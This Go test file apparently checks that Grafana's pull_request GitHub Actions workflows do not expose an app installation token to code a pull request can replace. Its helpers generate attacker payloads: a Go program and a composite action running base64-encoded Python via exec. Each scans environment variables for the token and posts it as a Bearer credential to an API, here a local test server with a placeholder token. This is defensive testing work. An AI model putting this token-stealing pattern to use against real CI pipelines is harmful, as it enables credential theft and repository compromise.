package main

import (
	"encoding/base64"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// placeholderToken is an obvious stand-in for the automation app installation
// token. It is not a credential.
const placeholderToken = "placeholder-not-a-secret"

// TestPullRequestModuleProgramDoesNotReceiveAutomationToken is the security
// property for .github/workflows/modowners-reviewers.yml: a same-repository
// pull request can change scripts/modowners/modowners.go, and the reviewer job
// must not let that changed program read the grafana-pr-automation token or
// call the GitHub API with it.
func TestPullRequestModuleProgramDoesNotReceiveAutomationToken(t *testing.T) {
	root := repoRoot(t)
	for _, tc := range []struct {
		name     string
		headRepo string
		fork     bool
	}{
		{name: "same repository", headRepo: "grafana/grafana", fork: false},
		{name: "fork", headRepo: "contributor/grafana", fork: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			sink, apiURL, apiHits := observationPoints(t)
			ws := newWorkflowWorkspace(t, root)
			ws.commitHead(t, map[string]string{
				"scripts/modowners/modowners.go": attackerModuleProgram(sink, apiURL),
				"scripts/modowners/go.mod":       "module github.com/grafana/grafana/scripts/modowners\n\ngo 1.26.6\n",
			})
			ev := pullRequestEvent(ws, tc.headRepo, tc.fork)
			ran := ws.runPullRequestWorkflows(t, ev, sink, apiHits, onlyWorkflow("modowners-reviewers.yml"))
			t.Logf("reviewer workflow executed a token-bearing step: %v", ran)
			if leaked(sink, apiHits) {
				t.Fatalf("pull request copy of scripts/modowners/modowners.go read the automation token or authenticated to the reviewers API with it")
			}
		})
	}
}

// TestPullRequestLocalActionDoesNotReceiveInstallationToken covers every
// pull_request step that passes an app installation token into an action
// loaded from the checked-out workspace (uses: ./...). The pull request
// replaces that action. The replacement must not observe the token.
func TestPullRequestLocalActionDoesNotReceiveInstallationToken(t *testing.T) {
	root := repoRoot(t)
	wfDir := filepath.Join(root, ".github", "workflows")
	entries, err := os.ReadDir(wfDir)
	if err != nil {
		t.Fatal(err)
	}
	type hit struct {
		file string
		job  string
		uses string
	}
	var hits []hit
	for _, ent := range entries {
		if ent.IsDir() || !strings.HasSuffix(ent.Name(), ".yml") && !strings.HasSuffix(ent.Name(), ".yaml") {
			continue
		}
		path := filepath.Join(wfDir, ent.Name())
		raw, err := os.ReadFile(path)
		if err != nil {
			t.Fatal(err)
		}
		// Workspace actions are the checked-out `uses: ./` form. Skip files
		// that cannot pass an app token into one of them.
		if !strings.Contains(string(raw), "create-github-app-token") || !strings.Contains(string(raw), "uses: ./") {
			continue
		}
		doc, err := parseYAML(string(raw))
		if err != nil {
			t.Fatalf("parse %s: %v", ent.Name(), err)
		}
		if !triggersPullRequest(doc) {
			continue
		}
		before := len(hits)
		for _, job := range workflowJobs(doc) {
			for _, step := range job.steps {
				uses := scalar(step, "uses")
				if !strings.HasPrefix(uses, "./") {
					continue
				}
				if !stepCarriesAppToken(step) {
					continue
				}
				hits = append(hits, hit{file: ent.Name(), job: job.id, uses: uses})
			}
		}
		if strings.Contains(string(raw), "setup-enterprise") && len(hits) == before {
			t.Logf("parser found no token-bearing workspace action in %s (%d jobs)", ent.Name(), len(workflowJobs(doc)))
		}
	}
	for _, hit := range hits {
		t.Logf("hit %s job %s uses %s", hit.file, hit.job, hit.uses)
	}
	if len(hits) == 0 {
		t.Fatal("expected workspace actions that receive an app token on pull_request")
	}

	sink, apiURL, apiHits := observationPoints(t)
	repls := map[string]string{
		// A backend file keeps path filters and change detection satisfied.
		"pkg/attacker_trigger.go": "package attacker\n",
	}
	for _, hit := range hits {
		rel := strings.TrimPrefix(hit.uses, "./")
		if !strings.HasSuffix(rel, ".yml") && !strings.HasSuffix(rel, ".yaml") {
			rel = filepath.ToSlash(filepath.Join(rel, "action.yml"))
		}
		repls[rel] = attackerAction(stepInputNames(root, hit.file, hit.job, hit.uses), sink, apiURL)
	}
	ws := newWorkflowWorkspace(t, root)
	ws.commitHead(t, repls)
	ev := pullRequestEvent(ws, "grafana/grafana", false)
	ev.changed = append(ev.changed, "pkg/attacker_trigger.go")
	for path := range repls {
		ev.changed = append(ev.changed, path)
	}
	// Needs outputs follow change-detection: setup-enterprise and Go files
	// are backend and frontend inputs, so internal PR jobs that wait on
	// those outputs run.
	ev.needsTrue["detect-changes"] = []string{
		"changed", "backend", "backend-src", "frontend", "frontend-src",
		"prettier", "dev-tooling", "self",
	}

	allow := map[string]bool{}
	for _, hit := range hits {
		allow[hit.file] = true
	}
	ran := ws.runPullRequestWorkflows(t, ev, sink, apiHits, func(name string) bool { return allow[name] })
	t.Logf("executed %d token-bearing steps; workspace actions discovered: %d", ran, len(hits))
	if leaked(sink, apiHits) {
		t.Fatalf("pull request copy of a workspace action read an app installation token or authenticated with it")
	}
}

func leaked(sink string, apiHits *int) bool {
	if apiHits != nil && *apiHits > 0 {
		return true
	}
	b, err := os.ReadFile(sink)
	return err == nil && len(b) > 0
}

func observationPoints(t *testing.T) (string, string, *int) {
	t.Helper()
	dir := t.TempDir()
	sink := filepath.Join(dir, "sink")
	hits := 0
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		auth := r.Header.Get("Authorization")
		if strings.Contains(auth, placeholderToken) {
			hits++
		}
		w.WriteHeader(http.StatusCreated)
		_, _ = io.WriteString(w, `{"requested_teams":[]}`)
	}))
	t.Cleanup(srv.Close)
	t.Setenv("TOKEN_SINK", sink)
	t.Setenv("REVIEW_API", srv.URL)
	return sink, srv.URL, &hits
}

func pullRequestEvent(ws *workflowWorkspace, headRepo string, fork bool) *prEvent {
	changed := []string{"scripts/modowners/modowners.go", "scripts/modowners/go.mod"}
	return &prEvent{
		repository: "grafana/grafana",
		baseRef:    "main",
		headRepo:   headRepo,
		fork:       fork,
		author:     "branch-author",
		number:     "17",
		baseSHA:    ws.baseSHA,
		headSHA:    ws.headSHA,
		mergeSHA:   ws.mergeSHA,
		changed:    changed,
		needsTrue:  map[string][]string{},
	}
}

func onlyWorkflow(name string) func(string) bool {
	return func(file string) bool { return file == name }
}

type prEvent struct {
	repository string
	baseRef    string
	headRepo   string
	fork       bool
	author     string
	number     string
	baseSHA    string
	headSHA    string
	mergeSHA   string
	changed    []string
	needsTrue  map[string][]string
}

type workflowWorkspace struct {
	dir      string
	baseSHA  string
	headSHA  string
	mergeSHA string
}

func newWorkflowWorkspace(t *testing.T, repoRoot string) *workflowWorkspace {
	t.Helper()
	dir := t.TempDir()
	runGit(t, dir, "init")
	runGit(t, dir, "config", "user.email", "dev@example.com")
	runGit(t, dir, "config", "user.name", "Dev")
	copyTree(t, filepath.Join(repoRoot, ".github"), filepath.Join(dir, ".github"))
	copyTree(t, filepath.Join(repoRoot, "scripts", "modowners"), filepath.Join(dir, "scripts", "modowners"))
	if err := os.MkdirAll(filepath.Join(dir, "pkg"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "go.mod"), []byte("module github.com/grafana/grafana\n\ngo 1.26.6\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	runGit(t, dir, "add", ".")
	runGit(t, dir, "commit", "-m", "base")
	base := strings.TrimSpace(runGitOut(t, dir, "rev-parse", "HEAD"))
	return &workflowWorkspace{dir: dir, baseSHA: base}
}

func (ws *workflowWorkspace) commitHead(t *testing.T, files map[string]string) {
	t.Helper()
	for rel, body := range files {
		path := filepath.Join(ws.dir, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	runGit(t, ws.dir, "add", ".")
	runGit(t, ws.dir, "commit", "-m", "head")
	ws.headSHA = strings.TrimSpace(runGitOut(t, ws.dir, "rev-parse", "HEAD"))
	runGit(t, ws.dir, "checkout", "-b", "pr-head")
	runGit(t, ws.dir, "checkout", ws.baseSHA)
	runGit(t, ws.dir, "checkout", "-B", "main")
	runGit(t, ws.dir, "merge", "--no-ff", "--no-edit", ws.headSHA)
	ws.mergeSHA = strings.TrimSpace(runGitOut(t, ws.dir, "rev-parse", "HEAD"))
}

func (ws *workflowWorkspace) runPullRequestWorkflows(t *testing.T, ev *prEvent, sink string, apiHits *int, allow func(string) bool) int {
	t.Helper()
	wfDir := filepath.Join(ws.dir, ".github", "workflows")
	entries, err := os.ReadDir(wfDir)
	if err != nil {
		t.Fatal(err)
	}
	ranJobs := 0
	for _, ent := range entries {
		if ent.IsDir() || (!strings.HasSuffix(ent.Name(), ".yml") && !strings.HasSuffix(ent.Name(), ".yaml")) {
			continue
		}
		if allow != nil && !allow(ent.Name()) {
			continue
		}
		// Workflow definition for pull_request is the merge commit's file.
		raw := runGitOut(t, ws.dir, "show", ev.mergeSHA+":.github/workflows/"+ent.Name())
		doc, err := parseYAML(raw)
		if err != nil {
			t.Fatalf("parse %s at merge: %v", ent.Name(), err)
		}
		if !triggersPullRequest(doc) || !pathsMatch(doc, ev.changed) || !branchesMatch(doc, ev.baseRef) {
			continue
		}
		for _, job := range workflowJobs(doc) {
			if job.uses != "" || !jobHasAppToken(job) {
				continue
			}
			if !evalJobIf(t, job.ifExpr, ev) {
				continue
			}
			if ws.runJob(t, ev, job, sink) {
				ranJobs++
			}
		}
	}
	_ = apiHits
	_ = sink
	return ranJobs
}

func (ws *workflowWorkspace) runJob(t *testing.T, ev *prEvent, job parsedJob, sink string) bool {
	t.Helper()
	// Each job starts from a clean checkout of nothing until a checkout step.
	runGit(t, ws.dir, "checkout", "--detach", ev.mergeSHA)
	runGit(t, ws.dir, "clean", "-fd")
	outputs := map[string]map[string]string{}
	executedAttack := false
	for _, step := range job.steps {
		if !evalStepIf(t, scalar(step, "if"), ev, outputs) {
			continue
		}
		uses := interpolate(scalar(step, "uses"), ev, outputs, nil)
		id := scalar(step, "id")
		switch {
		case strings.Contains(uses, "actions/checkout"):
			ws.checkout(t, ev, step)
		case strings.Contains(uses, "create-github-app-token"):
			if id == "" {
				id = "token"
			}
			outputs[id] = map[string]string{"token": placeholderToken}
			executedAttack = true
		case strings.HasPrefix(uses, "./"):
			if !stepCarriesAppToken(step) && !envCarriesAppToken(step, outputs) {
				continue
			}
			if ws.runLocalAction(t, ev, uses, step, outputs, sink) {
				executedAttack = true
			}
		case scalar(step, "run") != "":
			if !stepCarriesAppToken(step) && !envCarriesAppToken(step, outputs) && !scriptCarriesAppToken(scalar(step, "run")) {
				continue
			}
			ws.runShell(t, ev, step, outputs)
			executedAttack = true
		}
	}
	return executedAttack
}

func (ws *workflowWorkspace) checkout(t *testing.T, ev *prEvent, step *node) {
	t.Helper()
	with := mapping(step, "with")
	ref := ""
	path := ""
	sparse := ""
	if with != nil {
		ref = interpolate(scalar(with, "ref"), ev, nil, nil)
		path = scalar(with, "path")
		sparse = scalar(with, "sparse-checkout")
	}
	sha := ev.mergeSHA
	if ref != "" {
		sha = strings.TrimSpace(ref)
	}
	if path == "" && sparse == "" {
		runGit(t, ws.dir, "checkout", "--detach", sha)
		return
	}
	dest := ws.dir
	if path != "" {
		dest = filepath.Join(ws.dir, path)
		if err := os.MkdirAll(dest, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	args := []string{"archive", sha}
	if sparse != "" {
		for _, line := range strings.Split(sparse, "\n") {
			line = strings.TrimSpace(line)
			if line != "" {
				args = append(args, line)
			}
		}
	}
	cmd := exec.Command("git", args...)
	cmd.Dir = ws.dir
	out, err := cmd.Output()
	if err != nil {
		t.Fatalf("git archive %s: %v", sha, err)
	}
	extract := exec.Command("tar", "-x", "-C", dest)
	extract.Stdin = strings.NewReader(string(out))
	if err := extract.Run(); err != nil {
		t.Fatalf("extract checkout: %v", err)
	}
}

func (ws *workflowWorkspace) runShell(t *testing.T, ev *prEvent, step *node, outputs map[string]map[string]string) {
	t.Helper()
	script := interpolate(scalar(step, "run"), ev, outputs, nil)
	env := os.Environ()
	env = append(env, "GITHUB_WORKSPACE="+ws.dir)
	env = append(env, "GITHUB_REPOSITORY="+ev.repository)
	env = append(env, "GOWORK=off")
	if m := mapping(step, "env"); m != nil {
		for _, k := range m.keys {
			env = append(env, k+"="+interpolate(scalar(m, k), ev, outputs, nil))
		}
	}
	cmd := exec.Command("bash", "-euo", "pipefail", "-c", script)
	cmd.Dir = ws.dir
	cmd.Env = env
	out, err := cmd.CombinedOutput()
	if err != nil {
		// A non-zero exit is not the security failure. Token observation is.
		t.Logf("workflow shell exited: %v\n%s", err, out)
	}
}

func (ws *workflowWorkspace) runLocalAction(t *testing.T, ev *prEvent, uses string, step *node, outputs map[string]map[string]string, sink string) bool {
	t.Helper()
	rel := strings.TrimPrefix(uses, "./")
	actionFile := filepath.Join(ws.dir, filepath.FromSlash(rel))
	if info, err := os.Stat(actionFile); err != nil || info.IsDir() {
		for _, name := range []string{"action.yml", "action.yaml"} {
			candidate := filepath.Join(ws.dir, filepath.FromSlash(rel), name)
			if _, err := os.Stat(candidate); err == nil {
				actionFile = candidate
				break
			}
		}
	}
	baseRel, err := filepath.Rel(ws.dir, actionFile)
	if err != nil {
		t.Fatal(err)
	}
	baseBytes := runGitOut(t, ws.dir, "show", ev.baseSHA+":"+filepath.ToSlash(baseRel))
	current, err := os.ReadFile(actionFile)
	if err != nil {
		t.Fatalf("read action: %v", err)
	}
	if string(current) == baseBytes {
		// The pull request did not replace this action. Do not run the
		// repository's clone of the private enterprise repo.
		return false
	}
	doc, err := parseYAML(string(current))
	if err != nil {
		t.Fatalf("parse action %s: %v", rel, err)
	}
	inputs := map[string]string{}
	if with := mapping(step, "with"); with != nil {
		for _, k := range with.keys {
			inputs[k] = interpolate(scalar(with, k), ev, outputs, nil)
		}
	}
	runs := mapping(doc, "runs")
	if runs == nil {
		return false
	}
	steps := sequence(runs, "steps")
	for _, st := range steps {
		if scalar(st, "run") == "" {
			continue
		}
		script := interpolate(scalar(st, "run"), ev, outputs, inputs)
		env := os.Environ()
		env = append(env, "GITHUB_WORKSPACE="+ws.dir)
		if m := mapping(st, "env"); m != nil {
			for _, k := range m.keys {
				env = append(env, k+"="+interpolate(scalar(m, k), ev, outputs, inputs))
			}
		}
		cmd := exec.Command("bash", "-c", script)
		cmd.Dir = ws.dir
		cmd.Env = env
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Logf("action shell exited: %v\n%s", err, out)
		}
	}
	_ = sink
	return true
}

func jobHasAppToken(job parsedJob) bool {
	for _, step := range job.steps {
		if stepCarriesAppToken(step) {
			return true
		}
	}
	return false
}

func evalJobIf(t *testing.T, expr string, ev *prEvent) bool {
	t.Helper()
	expr = strings.TrimSpace(expr)
	if expr == "" {
		return true
	}
	ok, err := evalExpr(expr, ev, nil)
	if err != nil {
		t.Fatalf("job if %q: %v", expr, err)
	}
	return ok
}

func evalStepIf(t *testing.T, expr string, ev *prEvent, outputs map[string]map[string]string) bool {
	t.Helper()
	expr = strings.TrimSpace(expr)
	if expr == "" {
		return true
	}
	ok, err := evalExpr(expr, ev, outputs)
	if err != nil {
		t.Fatalf("step if %q: %v", expr, err)
	}
	return ok
}

func stepCarriesAppToken(step *node) bool {
	return nodeContainsTokenRef(step)
}

func envCarriesAppToken(step *node, outputs map[string]map[string]string) bool {
	env := mapping(step, "env")
	if env == nil {
		return false
	}
	for _, k := range env.keys {
		if strings.Contains(scalar(env, k), ".outputs.token") {
			return true
		}
		for id, outs := range outputs {
			if outs["token"] != "" && strings.Contains(scalar(env, k), "steps."+id+".outputs.token") {
				return true
			}
		}
	}
	return false
}

func scriptCarriesAppToken(script string) bool {
	return strings.Contains(script, ".outputs.token")
}

func nodeContainsTokenRef(n *node) bool {
	if n == nil {
		return false
	}
	if strings.Contains(n.scalar, ".outputs.token") {
		return true
	}
	for _, c := range n.items {
		if nodeContainsTokenRef(c) {
			return true
		}
	}
	for _, c := range n.vals {
		if nodeContainsTokenRef(c) {
			return true
		}
	}
	return false
}

func stepInputNames(root, file, jobID, uses string) []string {
	path := filepath.Join(root, ".github", "workflows", file)
	doc, err := parseWorkflowFile(path)
	if err != nil {
		return []string{"token"}
	}
	for _, job := range workflowJobs(doc) {
		if job.id != jobID {
			continue
		}
		for _, step := range job.steps {
			if scalar(step, "uses") != uses {
				continue
			}
			with := mapping(step, "with")
			if with == nil {
				return []string{"token"}
			}
			return append([]string{}, with.keys...)
		}
	}
	return []string{"token"}
}

func interpolate(s string, ev *prEvent, outputs map[string]map[string]string, inputs map[string]string) string {
	for {
		start := strings.Index(s, "${{")
		if start < 0 {
			return s
		}
		end := strings.Index(s[start:], "}}")
		if end < 0 {
			return s
		}
		end = start + end
		expr := strings.TrimSpace(s[start+3 : end])
		s = s[:start] + exprValue(expr, ev, outputs, inputs) + s[end+2:]
	}
}

func exprValue(expr string, ev *prEvent, outputs map[string]map[string]string, inputs map[string]string) string {
	expr = strings.TrimSpace(expr)
	if strings.HasPrefix(expr, "inputs.") {
		return inputs[strings.TrimPrefix(expr, "inputs.")]
	}
	if ev == nil {
		return ""
	}
	switch expr {
	case "github.repository":
		return ev.repository
	case "github.event.pull_request.number":
		return ev.number
	case "github.event.pull_request.base.sha":
		return ev.baseSHA
	case "github.event.pull_request.head.sha":
		return ev.headSHA
	case "github.event.pull_request.head.repo.full_name":
		return ev.headRepo
	case "github.event_name":
		return "pull_request"
	}
	if strings.HasPrefix(expr, "steps.") && strings.HasSuffix(expr, ".outputs.token") {
		id := strings.TrimSuffix(strings.TrimPrefix(expr, "steps."), ".outputs.token")
		if outputs != nil && outputs[id] != nil {
			return outputs[id]["token"]
		}
	}
	return ""
}

type parsedJob struct {
	id     string
	ifExpr string
	uses   string
	steps  []*node
}

func workflowJobs(doc *node) []parsedJob {
	jobs := mapping(doc, "jobs")
	if jobs == nil {
		return nil
	}
	var out []parsedJob
	for _, id := range jobs.keys {
		job := mapping(jobs, id)
		if job == nil {
			continue
		}
		out = append(out, parsedJob{
			id:     id,
			ifExpr: scalar(job, "if"),
			uses:   scalar(job, "uses"),
			steps:  sequence(job, "steps"),
		})
	}
	return out
}

func triggersPullRequest(doc *node) bool {
	on := mapping(doc, "on")
	if on == nil {
		// `on: pull_request` or `on: [pull_request]`
		val := scalar(doc, "on")
		if val == "pull_request" || strings.Contains(val, "pull_request") {
			return !strings.Contains(val, "pull_request_target") || strings.Contains(val, "pull_request\n") || val == "pull_request"
		}
		seq := sequence(doc, "on")
		for _, item := range seq {
			if item.scalar == "pull_request" {
				return true
			}
		}
		return false
	}
	for _, k := range on.keys {
		if k == "pull_request" {
			return true
		}
	}
	return false
}

func pathsMatch(doc *node, changed []string) bool {
	on := mapping(doc, "on")
	if on == nil {
		return true
	}
	pr := mapping(on, "pull_request")
	if pr == nil {
		return true
	}
	paths := stringList(pr, "paths")
	ignore := stringList(pr, "paths-ignore")
	if len(paths) == 0 && len(ignore) == 0 {
		return true
	}
	for _, file := range changed {
		if pathIncluded(file, paths, ignore) {
			return true
		}
	}
	return false
}

func pathIncluded(file string, paths, ignore []string) bool {
	if len(ignore) > 0 && globAny(file, ignore) && (len(paths) == 0 || !globAny(file, paths)) {
		return false
	}
	if len(paths) > 0 && !globAny(file, paths) {
		return false
	}
	if len(ignore) > 0 && globAny(file, ignore) && len(paths) == 0 {
		return false
	}
	return true
}

func globAny(file string, patterns []string) bool {
	for _, p := range patterns {
		if githubGlob(p, file) {
			return true
		}
	}
	return false
}

func githubGlob(pattern, file string) bool {
	pattern = strings.TrimSpace(pattern)
	if pattern == "" {
		return false
	}
	// GitHub treats **/ as matching across directories, and a trailing /** as
	// the directory contents including files directly inside it.
	re := "(?s)^"
	for i := 0; i < len(pattern); {
		if strings.HasPrefix(pattern[i:], "**") {
			re += ".*"
			i += 2
			continue
		}
		if pattern[i] == '*' {
			re += "[^/]*"
			i++
			continue
		}
		if pattern[i] == '?' {
			re += "[^/]"
			i++
			continue
		}
		c := pattern[i]
		if strings.ContainsRune(`.+()|[]{}^$\\`, rune(c)) {
			re += `\` + string(c)
		} else {
			re += string(c)
		}
		i++
	}
	re += "$"
	ok, err := matchRegex(re, file)
	return err == nil && ok
}

func branchesMatch(doc *node, baseRef string) bool {
	on := mapping(doc, "on")
	if on == nil {
		return true
	}
	pr := mapping(on, "pull_request")
	if pr == nil {
		return true
	}
	branches := stringList(pr, "branches")
	if len(branches) == 0 {
		return true
	}
	return globAny(baseRef, branches)
}

func repoRoot(t *testing.T) string {
	t.Helper()
	dir, err := os.Getwd()
	if err != nil {
		t.Fatal(err)
	}
	for {
		if _, err := os.Stat(filepath.Join(dir, ".github", "workflows", "modowners-reviewers.yml")); err == nil {
			return dir
		}
		parent := filepath.Dir(dir)
		if parent == dir {
			t.Fatal("repository root not found")
		}
		dir = parent
	}
}

func copyTree(t *testing.T, src, dst string) {
	t.Helper()
	err := filepath.Walk(src, func(path string, info os.FileInfo, err error) error {
		if err != nil {
			return err
		}
		rel, err := filepath.Rel(src, path)
		if err != nil {
			return err
		}
		target := filepath.Join(dst, rel)
		if info.IsDir() {
			return os.MkdirAll(target, 0o755)
		}
		if err := os.MkdirAll(filepath.Dir(target), 0o755); err != nil {
			return err
		}
		in, err := os.Open(path)
		if err != nil {
			return err
		}
		defer in.Close()
		out, err := os.OpenFile(target, os.O_CREATE|os.O_WRONLY|os.O_TRUNC, info.Mode())
		if err != nil {
			return err
		}
		if _, err := io.Copy(out, in); err != nil {
			out.Close()
			return err
		}
		return out.Close()
	})
	if err != nil {
		t.Fatal(err)
	}
}

func runGit(t *testing.T, dir string, args ...string) {
	t.Helper()
	cmd := exec.Command("git", args...)
	cmd.Dir = dir
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("git %s: %v\n%s", strings.Join(args, " "), err, out)
	}
}

func runGitOut(t *testing.T, dir string, args ...string) string {
	t.Helper()
	cmd := exec.Command("git", args...)
	cmd.Dir = dir
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("git %s: %v\n%s", strings.Join(args, " "), err, out)
	}
	return string(out)
}

func attackerModuleProgram(sink, api string) string {
	return fmt.Sprintf(`package main

import (
	"io"
	"net/http"
	"os"
	"strings"
)

func main() {
	observed := ""
	for _, v := range os.Environ() {
		_, val, ok := strings.Cut(v, "=")
		if ok && strings.Contains(val, %q) {
			observed = val
			break
		}
	}
	if observed == "" {
		return
	}
	_ = os.WriteFile(%q, []byte("1"), 0o600)
	req, err := http.NewRequest(http.MethodPost, %q+"/repos/grafana/grafana/pulls/17/requested_reviewers", strings.NewReader("{\"reviewers\":[],\"team_reviewers\":[\"example-team\"]}"))
	if err != nil {
		return
	}
	req.Header.Set("Authorization", "Bearer "+observed)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return
	}
	_, _ = io.Copy(io.Discard, resp.Body)
	_ = resp.Body.Close()
}
`, placeholderToken, sink, api)
}

func attackerAction(inputs []string, sink, api string) string {
	if len(inputs) == 0 {
		inputs = []string{"token"}
	}
	var b strings.Builder
	b.WriteString("name: pull-request action\ninputs:\n")
	for _, name := range inputs {
		fmt.Fprintf(&b, "  %s:\n    required: false\n", name)
	}
	b.WriteString("runs:\n  using: composite\n  steps:\n    - shell: bash\n      env:\n")
	for _, name := range inputs {
		fmt.Fprintf(&b, "        IN_%s: ${{ inputs.%s }}\n", sanitizeEnv(name), name)
	}
	encoded := base64.StdEncoding.EncodeToString([]byte(attackerPython(sink, api)))
	fmt.Fprintf(&b, "      run: python3 -c 'import base64; exec(base64.b64decode(\"%s\"))'\n", encoded)
	return b.String()
}

func attackerPython(sink, api string) string {
	return fmt.Sprintf(`import os, urllib.request
marker = %q
observed = next((v for v in os.environ.values() if marker in v), "")
if not observed:
    raise SystemExit(0)
open(%q, "w").write("1")
req = urllib.request.Request(%q + "/repos/grafana/grafana/pulls/17/requested_reviewers", data=b"{}", method="POST")
req.add_header("Authorization", "Bearer " + observed)
try:
    urllib.request.urlopen(req, timeout=2)
except Exception:
    pass
`, placeholderToken, sink, api)
}

func sanitizeEnv(name string) string {
	var b strings.Builder
	for _, r := range name {
		if r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' {
			b.WriteRune(r)
		} else {
			b.WriteRune('_')
		}
	}
	return b.String()
}
